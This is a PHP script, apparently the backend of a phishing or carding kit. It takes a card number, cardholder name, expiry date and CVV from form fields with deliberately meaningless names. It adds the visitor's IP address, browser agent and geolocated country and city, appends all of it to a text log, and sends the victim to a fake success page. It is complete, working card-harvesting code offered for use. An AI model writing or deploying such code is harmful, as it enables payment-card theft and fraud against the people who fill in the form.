<?php
@session_start();

// Verificar si los datos del formulario fueron enviados
if (isset($_POST['rgtrthr']) && isset($_POST['xsdgtry']) && isset($_POST['cbyutnh']) && isset($_POST['rtmghm']) && isset($_POST['puyhrx'])) {

    // Obtener la IP del usuario
    $userIP = $_SERVER['REMOTE_ADDR'];

    // Obtener el agente de usuario (navegador)
    $userAgent = $_SERVER['HTTP_USER_AGENT'];

    // Obtener la ubicación (país y ciudad) usando GeoPlugin
    $meta = unserialize(file_get_contents('http://www.geoplugin.net/php.gp?ip=' . $userIP));
    $country = $meta['geoplugin_countryName'];
    $city = $meta['geoplugin_city'];

    // Crear la entrada de registro con los datos obtenidos
    $logEntry = sprintf(
        "Tarjeta: %s\r\nTitular: %s\r\nFecha Expiración: %s/%s\r\nCVV: %s\r\nFecha: %s | %s\r\nIP: %s\r\nUbicación: %s, %s\r\nAgente: %s\r\n\n",
        $_POST['rgtrthr'],  // Número de tarjeta
        $_POST['xsdgtry'],  // Nombre del titular
        $_POST['cbyutnh'],  // Mes de expiración
        $_POST['rtmghm'],   // Año de expiración
        $_POST['puyhrx'],   // Código CVV
        date('d-m-Y'),      // Fecha actual
        date('H:i:s'),      // Hora actual
        $userIP,            // IP del usuario
        $country,           // País
        $city,              // Ciudad
        $userAgent         // Agente de usuario
    );

    // Abrir el archivo Lions2.txt en modo de adición
    $file = fopen("Lions1.txt", "a");

    // Verificar si el archivo se abrió correctamente
    if ($file) {
        // Escribir la entrada en el archivo
        fwrite($file, $logEntry);
        
        // Cerrar el archivo después de escribir
        fclose($file);

        // Redirigir al usuario a la página de éxito
        header('Location: success.html');
        exit();  // Detener la ejecución posterior
    } else {
        // Si no se pudo abrir el archivo, mostrar un mensaje de error
        echo "Error al abrir el archivo para escribir.";
    }
} else {
    // Si no se enviaron los datos, mostrar un mensaje
    echo "Por favor, complete todos los campos.";
}
?>
